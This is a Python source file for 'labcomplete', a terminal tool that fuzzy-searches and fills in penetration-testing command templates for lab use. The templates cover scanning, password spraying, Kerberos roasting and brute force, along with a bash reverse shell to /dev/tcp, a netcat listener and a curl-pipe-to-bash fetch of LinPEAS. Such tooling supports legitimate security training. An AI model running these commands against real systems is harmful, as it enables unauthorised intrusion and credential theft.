#!/usr/bin/env python3
"""
labcomplete.py — interactive autocomplete + command library for authorised security labs.

Zero dependencies (Python 3.9+ stdlib only).

Features
  - Fuzzy search over a curated command library (type less, find more).
  - Tab-completion while typing (readline) over titles, tools and tags.
  - Persistent session variables ($IP, $DOMAIN, $PORT, $USER, $PASS, $LIST, $HASH)
    stored in ~/.labcomplete_vars.json — set once, substituted everywhere.
  - Actions: copy to clipboard, edit in $EDITOR, run (with confirmation), save to log.
  - Session history log (~/.labcomplete_history.log) — your lab notes write themselves.
  - Wordlist existence check with suggestions when a default path is missing.

Usage
  ./labcomplete.py                 interactive mode
  ./labcomplete.py --list          list all commands
  ./labcomplete.py --search "smb"  fuzzy search, print templates
  ./labcomplete.py --var IP=10.10.10.5
  ./labcomplete.py --vars
  ./labcomplete.py --install-completion

Interactive shell words:  <query> | vars | history | help | quit
After picking a command:  c=copy  e=edit  r=run  s=save-only  b=back  q=quit
"""

from __future__ import annotations

import argparse
import difflib
import json
import os
import re
import shlex
import shutil
import subprocess
import sys
import threading
import time
from contextlib import contextmanager
from pathlib import Path

VARS_PATH = Path.home() / ".labcomplete_vars.json"
HISTORY_PATH = Path.home() / ".labcomplete_history.log"

# --------------------------------------------------------------------------
# Terminal styling (ANSI). Active only on a real TTY; NO_COLOR disables.
# --------------------------------------------------------------------------
USE_COLOR = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
RESET = "\033[0m"
BOLD, DIM = "1", "2"
RED, GREEN, YELLOW, BLUE, MAGENTA, CYAN = "31", "32", "33", "34", "35", "36"

CAT_COLORS = {
    "recon": CYAN,
    "web": GREEN,
    "ad": MAGENTA,
    "linux": YELLOW,
    "windows": BLUE,
    "post": RED,
    "cracking": "35",
    "misc": DIM,
    "custom": "36",
}


def c(code: str, s: str) -> str:
    return f"\033[{code}m{s}{RESET}" if USE_COLOR else s


def bold(s: str) -> str:
    return c(BOLD, s)


def dim(s: str) -> str:
    return c(DIM, s)


def cat_chip(cat: str) -> str:
    return c(CAT_COLORS.get(cat, CYAN), f"[{cat:<8s}]")


def highlight_vars(text: str, vars_: dict) -> str:
    if not USE_COLOR:
        return text
    # single-pass substitution of long values only (>=4 chars): IP, domain,
    # user, paths. Short values (PORT=80, MODE=0) would corrupt other text.
    vals = sorted({str(v) for v in vars_.values() if len(str(v).strip()) >= 4},
                  key=len, reverse=True)
    if not vals:
        return text
    pat = re.compile("|".join(map(re.escape, vals)))
    return pat.sub(lambda m: c(YELLOW, m.group(0)), text)


@contextmanager
def spinner(label: str):
    """Tiny braille spinner while a quick check runs (TTY only)."""
    if not USE_COLOR:
        yield
        return
    stop = threading.Event()

    def spin() -> None:
        frames = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"
        i = 0
        while not stop.is_set():
            sys.stdout.write(f"\r{c(CYAN, frames[i % len(frames)])} {label}   ")
            sys.stdout.flush()
            i += 1
            time.sleep(0.08)

    t = threading.Thread(target=spin, daemon=True)
    t.start()
    try:
        yield
    finally:
        stop.set()
        t.join(timeout=1)
        sys.stdout.write("\r" + " " * (len(label) + 6) + "\r")
        sys.stdout.flush()


def banner(vars_: dict) -> None:
    if not USE_COLOR:
        print("labcomplete — authorised labs only. Type to search (Tab completes), "
              "'vars' shows variables, 'history' shows your log, 'quit' exits.\n")
        return
    width = 68
    favs = len(load_favs())
    ip = vars_.get("IP") or "no target set"
    lines = [
        f"{bold('LABCOMPLETE')}  {dim('terminal autocomplete for authorised labs')}",
        dim("─" * width),
        f"  {c(CYAN, str(len(COMMANDS)))} commands   "
        f"{c(MAGENTA, str(favs))} favorites   "
        f"target: {c(YELLOW, str(ip))}",
        dim("  type to fuzzy-search · Tab completes · 'vars' variables · 'history' log · 'quit' exits"),
    ]
    print("╭" + "─" * width + "╮")
    for ln in lines:
        plain_len = len(re.sub(r"\033\[[0-9;]*m", "", ln))
        print(ln + " " * max(0, width - plain_len) + "│")
    print("╰" + "─" * width + "╯\n")

# --------------------------------------------------------------------------
# Command library. Templates use {IP} {DOMAIN} {PORT} {USER} {PASS} {LIST} {HASH}.
# Authorised-lab use only — replace placeholders with your scoped targets.
# --------------------------------------------------------------------------
COMMANDS: list[dict] = [
    # ---- recon ----
    {"cat": "recon", "title": "Nmap — quick service scan", "tool": "nmap",
     "tags": "ports service version discovery", "cmd": "nmap -sV -sC -T4 -p- {IP} -oN nmap-full-{IP}.txt"},
    {"cat": "recon", "title": "Nmap — top ports fast", "tool": "nmap",
     "tags": "ports quick", "cmd": "nmap -sV -sC -T4 --top-ports 100 {IP} -oN nmap-top-{IP}.txt"},
    {"cat": "recon", "title": "Nmap — UDP top ports", "tool": "nmap",
     "tags": "udp ports snmp dns dhcp", "cmd": "nmap -sU --top-ports 50 {IP} -oN nmap-udp-{IP}.txt"},
    {"cat": "recon", "title": "Nmap — vulnerability scripts", "tool": "nmap",
     "tags": "vuln scripts cve", "cmd": "nmap --script vuln -p {PORT} {IP} -oN nmap-vuln-{IP}.txt"},
    {"cat": "recon", "title": "RustScan — all ports fast, then Nmap", "tool": "rustscan",
     "tags": "ports fast full", "cmd": "rustscan -a {IP} -- -sV -sC -oN rustscan-{IP}.txt"},
    {"cat": "recon", "title": "Ping sweep a /24", "tool": "nmap",
     "tags": "hosts discovery alive sweep", "cmd": "nmap -sn {IP}/24 -oG ping-{IP}.txt"},

    # ---- web ----
    {"cat": "web", "title": "Gobuster — directory fuzz", "tool": "gobuster",
     "tags": "dirs hidden paths fuzz", "cmd": "gobuster dir -u http://{IP}:{PORT} -w {LIST} -x php,html,txt -q -t 40"},
    {"cat": "web", "title": "ffuf — directory fuzz (filtered)", "tool": "ffuf",
     "tags": "dirs fuzz filter clusterbomb", "cmd": "ffuf -u http://{IP}:{PORT}/FUZZ -w {LIST} -mc all -fc 404 -t 40"},
    {"cat": "web", "title": "ffuf — vhost fuzz", "tool": "ffuf",
     "tags": "vhost subdomain fuzz", "cmd": "ffuf -u http://{IP}:{PORT} -H 'Host: FUZZ.{DOMAIN}' -w {LIST} -fs 0"},
    {"cat": "web", "title": "Feroxbuster — recursive dirs", "tool": "feroxbuster",
     "tags": "dirs recursive deep", "cmd": "feroxbuster -u http://{IP}:{PORT} -w {LIST} -d 2 --silent"},
    {"cat": "web", "title": "SQLMap — test a parameter", "tool": "sqlmap",
     "tags": "sqli injection database", "cmd": "sqlmap -u 'http://{IP}:{PORT}/page.php?id=1' --batch --level=3 --risk=2 --dbs"},
    {"cat": "web", "title": "Nikto — web server scan", "tool": "nikto",
     "tags": "vuln scan server misconfig", "cmd": "nikto -h http://{IP}:{PORT} -o nikto-{IP}.txt"},
    {"cat": "web", "title": "Curl — headers + TLS info", "tool": "curl",
     "tags": "headers tls http check", "cmd": "curl -skI https://{DOMAIN} && echo | openssl s_client -connect {DOMAIN}:443 -servername {DOMAIN} 2>/dev/null | grep -E 'subject|issuer|NotAfter'"},
    {"cat": "web", "title": "WhatWeb / Wappalyzer-style fingerprint", "tool": "whatweb",
     "tags": "fingerprint tech cms", "cmd": "whatweb -v http://{IP}:{PORT}"},

    # ---- ad (Active Directory labs) ----
    {"cat": "ad", "title": "NetExec — SMB session/admin check", "tool": "nxc",
     "tags": "smb windows auth domain", "cmd": "nxc smb {IP} -u {USER} -p {PASS} --shares"},
    {"cat": "ad", "title": "NetExec — password spray (lab list)", "tool": "nxc",
     "tags": "smb spray passwords lockout careful", "cmd": "nxc smb {IP} -u {LIST_USERS} -p {LIST} --continue-on-success"},
    {"cat": "ad", "title": "enum4linux-ng — full SMB enumeration", "tool": "enum4linux-ng",
     "tags": "smb users shares domain enum", "cmd": "enum4linux-ng -A {IP} -oA enum-{IP}"},
    {"cat": "ad", "title": "smbclient — list shares anonymously", "tool": "smbclient",
     "tags": "smb anonymous shares", "cmd": "smbclient -L //{IP} -N"},
    {"cat": "ad", "title": "BloodHound collector (SharpHound zip)", "tool": "bloodhound",
     "tags": "ad attack paths graph kerberos", "cmd": "bloodhound-python -u {USER} -p {PASS} -d {DOMAIN} -ns {IP} -c All"},
    {"cat": "ad", "title": "Certipy — find AD CS templates", "tool": "certipy",
     "tags": "adcs certificate esc templates", "cmd": "certipy find -u {USER}@{DOMAIN} -p {PASS} -dc-ip {IP}"},
    {"cat": "ad", "title": "Impacket — GetNPUsers (AS-REP roast check)", "tool": "impacket",
     "tags": "kerberos roast asrep", "cmd": "GetNPUsers.py {DOMAIN}/ -usersfile {LIST_USERS} -dc-ip {IP} -request -outputfile asrep.txt"},

    # ---- linux ----
    {"cat": "linux", "title": "Local enum — whoami & sudo", "tool": "shell",
     "tags": "privilege escalation local sudo suid", "cmd": "id; whoami; hostname; sudo -l; find / -perm -4000 -type f 2>/dev/null"},
    {"cat": "linux", "title": "LinPEAS — local privilege enumeration", "tool": "linpeas",
     "tags": "privesc local enum automatic", "cmd": "curl -sL {LINPEAS_URL} | bash -s -- -a 2>&1 | tee linpeas-{HOST}.txt"},
    {"cat": "linux", "title": "SUID binaries quick list", "tool": "find",
     "tags": "suid privesc local", "cmd": "find / -perm -4000 -type f -exec ls -l {} \\; 2>/dev/null"},
    {"cat": "linux", "title": "Writable paths owned by others", "tool": "find",
     "tags": "writable privesc paths service", "cmd": "find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|run|var/run)' | head -50"},
    {"cat": "linux", "title": "SSH login (key/agent)", "tool": "ssh",
     "tags": "ssh login remote shell", "cmd": "ssh -o StrictHostKeyChecking=accept-new {USER}@{IP}"},

    # ---- windows ----
    {"cat": "windows", "title": "Basic WinRM login check", "tool": "evil-winrm",
     "tags": "winrm powershell remote", "cmd": "evil-winrm -i {IP} -u {USER} -p {PASS}"},
    {"cat": "windows", "title": "Local Windows enum bundle", "tool": "powershell",
     "tags": "windows local enum privs unquoted", "cmd": 'powershell -c "whoami /priv; icacls .; Get-Service | select Name,Status"'},
    {"cat": "windows", "title": "Unquoted service paths check", "tool": "wmic",
     "tags": "unquoted service path privesc", "cmd": 'wmic service get name,pathname,startmode | findstr /i /v "C:\\Windows"'},

    # ---- post / exploitation helpers ----
    {"cat": "post", "title": "Reverse shell — bash (lab listener first)", "tool": "bash",
     "tags": "reverse shell connectback listener", "cmd": "bash -c 'bash -i >& /dev/tcp/{IP}/{PORT} 0>&1'"},
    {"cat": "post", "title": "Netcat listener", "tool": "nc",
     "tags": "listener reverse shell catch", "cmd": "nc -lvnp {PORT}"},
    {"cat": "post", "title": "Python HTTP server (transfer files)", "tool": "python3",
     "tags": "http server file transfer", "cmd": "python3 -m http.server {PORT} --bind 0.0.0.0"},
    {"cat": "post", "title": "Curl file download to lab box", "tool": "curl",
     "tags": "download transfer payload", "cmd": "curl -sO http://{IP}:{PORT}/{FILE} && ls -l {FILE}"},

    # ---- cracking ----
    {"cat": "cracking", "title": "John — crack a hash file", "tool": "john",
     "tags": "hash crack password john", "cmd": "john --wordlist={LIST} --format={FMT} {HASHFILE}"},
    {"cat": "cracking", "title": "Hashcat — GPU crack (mode by hash type)", "tool": "hashcat",
     "tags": "hashcat gpu crack mode", "cmd": "hashcat -m {MODE} -a 0 {HASHFILE} {LIST}"},
    {"cat": "cracking", "title": "Hydra — SSH brute (lab, lockout-aware)", "tool": "hydra",
     "tags": "ssh brute login slow", "cmd": "hydra -l {USER} -P {LIST} ssh://{IP} -t 4 -V"},

    # ---- misc ----
    {"cat": "misc", "title": "Dig — DNS records for a domain", "tool": "dig",
     "tags": "dns records subdomains", "cmd": "dig +short {DOMAIN}; dig MX {DOMAIN}; dig NS {DOMAIN}"},
    {"cat": "misc", "title": "OpenSSL — certificate expiry check", "tool": "openssl",
     "tags": "tls cert expiry ssl", "cmd": "echo | openssl s_client -connect {DOMAIN}:443 -servername {DOMAIN} 2>/dev/null | openssl x509 -noout -dates -subject -issuer"},
    {"cat": "misc", "title": "Encode/decode helpers (base64/hex)", "tool": "shell",
     "tags": "base64 hex encode decode", "cmd": "echo -n '{TEXT}' | base64 -w0; echo; echo -n '{TEXT}' | xxd -p"},
]

CUSTOM_PATH = Path.home() / ".labcomplete_custom.json"
FAVS_PATH = Path.home() / ".labcomplete_favs.json"


def _load_json_list(path: Path) -> list:
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
        return data if isinstance(data, list) else []
    except Exception:
        return []


def load_favs() -> set:
    return set(_load_json_list(FAVS_PATH))


def save_favs(favs: set) -> None:
    FAVS_PATH.write_text(json.dumps(sorted(favs), indent=2), encoding="utf-8")


# user-saved commands (via --save-prev) merge into the library
for _custom in _load_json_list(CUSTOM_PATH):
    if isinstance(_custom, dict) and "cmd" in _custom and "title" in _custom:
        COMMANDS.append({
            "cat": _custom.get("cat", "custom"),
            "title": _custom["title"],
            "tool": _custom.get("tool", _custom["cmd"].split()[0] if _custom["cmd"].split() else "?"),
            "tags": _custom.get("tags", "saved custom"),
            "cmd": _custom["cmd"],
        })

FAVS = load_favs()

VAR_DEFAULTS = {
    "IP": "",
    "DOMAIN": "",
    "PORT": "80",
    "USER": "",
    "PASS": "",
    "LIST": "/usr/share/wordlists/dirb/common.txt",
    "LIST_USERS": "/usr/share/wordlists/users.txt",
    "HASH": "",
    "HASHFILE": "hashes.txt",
    "FMT": "raw-md5",
    "MODE": "0",
    "FILE": "payload",
    "HOST": "thishost",
    "LINPEAS_URL": "https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh",
    "TEXT": "hello",
}

WORDLIST_CANDIDATES = [
    "/usr/share/wordlists/rockyou.txt.gz",
    "/usr/share/wordlists/rockyou.txt",
    "/usr/share/wordlists/dirb/common.txt",
    "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt",
    "/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt",
]


# ---------------------------------------------------------------- vars ----

def load_vars() -> dict:
    vars_ = dict(VAR_DEFAULTS)
    if VARS_PATH.exists():
        try:
            vars_.update(json.loads(VARS_PATH.read_text(encoding="utf-8")))
        except Exception:
            pass
    return vars_


def save_vars(vars_: dict) -> None:
    VARS_PATH.write_text(json.dumps(vars_, indent=2), encoding="utf-8")


def needed_vars(template: str) -> list[str]:
    out = []
    for tok in ("{IP}", "{DOMAIN}", "{PORT}", "{USER}", "{PASS}", "{LIST}",
                "{LIST_USERS}", "{HASH}", "{HASHFILE}", "{FMT}", "{MODE}",
                "{FILE}", "{HOST}", "{LINPEAS_URL}", "{TEXT}"):
        name = tok[1:-1]
        if tok in template and name not in out:
            out.append(name)
    return out


def render(template: str, vars_: dict) -> str:
    out = template
    for name, value in vars_.items():
        out = out.replace("{" + name + "}", str(value))
    return out


def warn_wordlist(vars_: dict) -> None:
    lst = vars_.get("LIST", "")
    if lst and not Path(lst).exists():
        found = [p for p in WORDLIST_CANDIDATES if Path(p).exists()]
        print(f"  ! wordlist not found: {lst}")
        if found:
            print(f"  ! available on this box: {', '.join(found)}")
        else:
            print("  ! no standard wordlist found — install seclists or fix $LIST")


def prompt_missing(template: str, vars_: dict) -> dict:
    for name in needed_vars(template):
        if not str(vars_.get(name, "")).strip():
            default = VAR_DEFAULTS.get(name, "")
            hint = f" [{default}]" if default else ""
            val = input(f"  ${name}{hint}: ").strip()
            if val:
                vars_[name] = val
            elif default:
                vars_[name] = default
    return vars_


# --------------------------------------------------------------- search ----

def score(query: str, entry: dict) -> float:
    q = query.lower().strip()
    if not q:
        return 0.5
    hay_title = entry["title"].lower()
    hay = f"{entry['title']} {entry['tool']} {entry['cat']} {entry['tags']} {entry['cmd']}".lower()
    s = difflib.SequenceMatcher(None, q, hay_title).ratio() * 2.0
    s += difflib.SequenceMatcher(None, q, hay).ratio()
    # subsequence bonus (fzf-style): every query char in order
    it = iter(hay)
    if all(any(ch == c for c in it) for ch in q.replace(" ", "")):
        s += 1.0
    if q in hay_title:
        s += 1.5
    if q in entry["tool"].lower():
        s += 1.0
    for word in q.split():
        if word in hay:
            s += 0.4
    if entry["title"] in FAVS:
        s += 2.0
    return s


def search(query: str, cat: str | None = None, limit: int = 8) -> list[dict]:
    pool = [c for c in COMMANDS if not cat or c["cat"] == cat]
    ranked = sorted(pool, key=lambda c: score(query, c), reverse=True)
    return ranked[:limit]


def print_entry(i: int, entry: dict, vars_: dict) -> None:
    star = c(YELLOW, " ★") if entry["title"] in FAVS else ""
    print(f"  {c(CYAN, bold(str(i)))}. {cat_chip(entry['cat'])} {bold(entry['title'])}  {dim('(' + entry['tool'] + ')')}{star}")
    print(f"     {highlight_vars(render(entry['cmd'], vars_), vars_)}")


# ---------------------------------------------------------------- actions ----

def copy_clipboard(text: str) -> bool:
    for cmd in (["wl-copy"], ["xclip", "-selection", "clipboard"], ["xsel", "--clipboard", "--input"], ["pbcopy"]):
        exe = shutil.which(cmd[0])
        if exe:
            try:
                subprocess.run([exe, *cmd[1:]], input=text.encode(), check=False, timeout=10)
                return True
            except Exception:
                pass
    return False


def log_action(kind: str, entry: dict, rendered: str) -> None:
    stamp = time.strftime("%Y-%m-%d %H:%M:%S")
    with HISTORY_PATH.open("a", encoding="utf-8") as f:
        f.write(f"[{stamp}] {kind:6s} [{entry['cat']}] {entry['title']}\n    {rendered}\n")


def choose_action(entry: dict, vars_: dict) -> str:
    vars_ = prompt_missing(entry["cmd"], vars_)
    save_vars(vars_)
    rendered = render(entry["cmd"], vars_)
    warn_wordlist(vars_)
    print(f"\n  {cat_chip(entry['cat'])} {bold(entry['title'])}")
    print(f"  {c(GREEN, bold('$'))} {highlight_vars(rendered, vars_)}\n")
    print(f"  {c(CYAN, 'c')}=copy  {c(CYAN, 'e')}=edit in $EDITOR  {c(CYAN, 'r')}=run (asks first)  "
          f"{c(CYAN, 'f')}=favorite  {c(CYAN, 's')}=save to log  {c(CYAN, 'b')}=back  {c(CYAN, 'q')}=quit")
    while True:
        try:
            choice = input("  action> ").strip().lower()
        except EOFError:
            return "q"
        if choice == "c":
            ok = copy_clipboard(rendered)
            print(c(GREEN, "  ✓ copied to clipboard.") if ok else f"  (no clipboard tool — copy this:\n  {rendered})")
            log_action("copy", entry, rendered)
            return "b"
        if choice == "e":
            editor = os.environ.get("EDITOR", "nano")
            tmp = Path("/tmp/labcomplete_cmd.sh")
            tmp.write_text(rendered + "\n", encoding="utf-8")
            subprocess.run([editor, str(tmp)])
            edited = tmp.read_text(encoding="utf-8").strip()
            print(f"  edited:\n  {edited}")
            log_action("edit", entry, edited)
            return "b"
        if choice == "r":
            ip = str(vars_.get("IP", "")).strip()
            if ip and shutil.which("ping"):
                with spinner(f"checking {ip} ..."):
                    probe = subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                                           capture_output=True, text=True)
                if probe.returncode != 0:
                    print(c(YELLOW, f"  ! pre-check: {ip} did not answer ping "
                        "(host-only lab net? ICMP filtered? — continuing anyway if you confirm)"))
            confirm = input(f"  run this now? [y/N] ").strip().lower()
            if confirm == "y":
                print("  running (Ctrl+C to stop)...")
                log_action("run", entry, rendered)
                try:
                    subprocess.run(shlex.split(rendered))
                except KeyboardInterrupt:
                    print("  interrupted.")
            else:
                print("  skipped.")
            return "b"
        if choice == "f":
            title = entry["title"]
            if title in FAVS:
                FAVS.discard(title)
                print(dim("  removed from favorites."))
            else:
                FAVS.add(title)
                print(c(YELLOW, "  ★ added to favorites (boosted in search, list with 'favs')."))
            save_favs(FAVS)
            return "b"
        if choice == "s":
            log_action("save", entry, rendered)
            print(c(GREEN, f"  ✓ saved to {HISTORY_PATH}"))
            return "b"
        if choice == "b":
            return "b"
        if choice == "q":
            return "q"
        print("  pick c / e / r / s / b / q")


# ------------------------------------------------------------ interactive ----

def setup_readline() -> None:
    try:
        import readline
    except ImportError:
        return
    words = set()
    for c in COMMANDS:
        for w in f"{c['title']} {c['tool']} {c['cat']} {c['tags']}".split():
            words.add(w.strip("—-*,").lower())
    words.update({"vars", "history", "help", "quit", "favs"})
    vocab = sorted(words)

    def completer(text, state):
        matches = [w for w in vocab if w.startswith(text.lower())]
        return matches[state] if state < len(matches) else None

    readline.set_completer(completer)
    readline.parse_and_bind("tab: complete")


def interactive() -> int:
    vars_ = load_vars()
    setup_readline()
    banner(vars_)
    while True:
        try:
            query = input(c(CYAN, bold("lab> "))).strip()
        except (EOFError, KeyboardInterrupt):
            print("\nbye.")
            return 0
        if not query:
            continue
        low = query.lower()
        if low in ("quit", "exit", "q"):
            return 0
        if low == "help":
            print(__doc__.split("Usage")[1].split("Interactive")[0].strip())
            continue
        if low == "vars":
            for k in sorted(vars_):
                print(f"  {k}={vars_[k]}")
            print("  set persistently: ./labcomplete.py --var IP=10.10.10.5")
            continue
        if low == "history":
            if HISTORY_PATH.exists():
                lines = HISTORY_PATH.read_text(encoding="utf-8").splitlines()
                print("\n".join(lines[-30:]) or "  (empty)")
            else:
                print("  (no history yet)")
            continue

        if low == "favs":
            results = [c for c in COMMANDS if c["title"] in FAVS]
            if not results:
                print("  (no favorites yet — pick a command and press f)")
                continue
        else:
            results = search(query)
        if not results:
            print("  no matches — try fewer words or a tool name (nmap, ffuf, smb...).")
            continue
        print()
        print(dim(f"  ── {len(results)} match(es) for {query!r} " + "─" * max(0, 40 - len(query))))
        for i, entry in enumerate(results, 1):
            print_entry(i, entry, vars_)
        pick = input("\n  pick number (Enter = first, b = back)> ").strip().lower()
        if pick in ("b", "q", "") and pick != "":
            if pick == "q":
                return 0
            continue
        try:
            idx = int(pick) if pick else 1
            entry = results[idx - 1]
        except (ValueError, IndexError):
            print("  invalid pick.")
            continue
        if choose_action(entry, vars_) == "q":
            return 0


# ------------------------------------------------------------------ main ----

def save_prev(title: str | None) -> int:
    """Capture the last shell command into the custom library (pet-style)."""
    histfile = Path(os.environ.get("HISTFILE", str(Path.home() / ".bash_history")))
    if not histfile.exists():
        print(f"no history file at {histfile}")
        return 1
    lines = [ln.strip() for ln in histfile.read_text(encoding="utf-8", errors="replace").splitlines() if ln.strip()]
    if not lines:
        print("history is empty")
        return 1
    cmd = lines[-1]
    # strip bash extended-history timestamp numbers
    parts = cmd.split(None, 1)
    if parts[0].isdigit() and len(parts) > 1:
        cmd = parts[1]
    tool = cmd.split()[0] if cmd.split() else "?"
    entry = {
        "cat": "custom",
        "title": title or f"Saved: {cmd[:48]}",
        "tool": tool,
        "tags": "saved prev custom",
        "cmd": cmd,
    }
    custom = _load_json_list(CUSTOM_PATH)
    custom.append(entry)
    CUSTOM_PATH.write_text(json.dumps(custom, indent=2), encoding="utf-8")
    print(f"saved to library: [{entry['cat']}] {entry['title']}")
    print(f"  {cmd}")
    return 0


def install_completion() -> int:
    here = Path(__file__).resolve()
    snippet = (
        '# labcomplete tab-completion (installed by labcomplete.py)\n'
        f'alias lab="{sys.executable} {here}"\n'
        '_labcomplete() {\n'
        '  local cur="${COMP_WORDS[COMP_CWORD]}"\n'
        '  local titles=$(python3 -c "import importlib.util;'
        ' s=importlib.util.spec_from_file_location(\'lc\', \'' + str(here) + '\');'
        ' m=importlib.util.module_from_spec(s); s.loader.exec_module(m);'
        ' print(\' \'.join(c[\'title\'] for c in m.COMMANDS))" 2>/dev/null)\n'
        '  COMPREPLY=( $(compgen -W "$titles --list --search --vars" -- "$cur") )\n'
        '}\n'
        'complete -F _labcomplete labcomplete.py lab\n'
    )
    target = Path.home() / ".labcomplete-completion.bash"
    target.write_text(snippet, encoding="utf-8")
    print(f"wrote {target}")
    print("activate it with:")
    print(f'  echo "source {target}" >> ~/.bashrc && source ~/.bashrc')
    return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Lab command autocomplete (authorised labs only)")
    ap.add_argument("--list", action="store_true", help="list all commands")
    ap.add_argument("--search", metavar="Q", help="fuzzy search and print templates")
    ap.add_argument("--cat", metavar="CAT", help="filter by category (recon/web/ad/linux/windows/post/cracking/misc)")
    ap.add_argument("--var", action="append", metavar="K=V", help="set a persistent variable (repeatable)")
    ap.add_argument("--vars", action="store_true", help="print current variables")
    ap.add_argument("--install-completion", action="store_true", help="write bash completion snippet")
    ap.add_argument("--save-prev", nargs="?", const="", metavar="TITLE",
                    help="save the last shell-history command into the library")
    args = ap.parse_args(argv)

    vars_ = load_vars()
    if args.var:
        for item in args.var:
            if "=" not in item:
                print(f"bad --var {item!r} (expected K=V)", file=sys.stderr)
                return 2
            k, v = item.split("=", 1)
            vars_[k.strip().upper()] = v.strip()
        save_vars(vars_)
        print(f"saved -> {VARS_PATH}")
    if args.vars:
        for k in sorted(vars_):
            print(f"{k}={vars_[k]}")
        return 0
    if args.install_completion:
        return install_completion()
    if args.save_prev is not None:
        return save_prev(args.save_prev or None)
    if args.list:
        print(bold(f"── Command library ({len(COMMANDS)} templates) ──"))
        for i, entry in enumerate(COMMANDS, 1):
            if args.cat and entry["cat"] != args.cat:
                continue
            print_entry(i, entry, vars_)
        return 0
    if args.search is not None:
        results = search(args.search, cat=args.cat, limit=20)
        for i, entry in enumerate(results, 1):
            print_entry(i, entry, vars_)
        return 0
    return interactive()


if __name__ == "__main__":
    raise SystemExit(main())
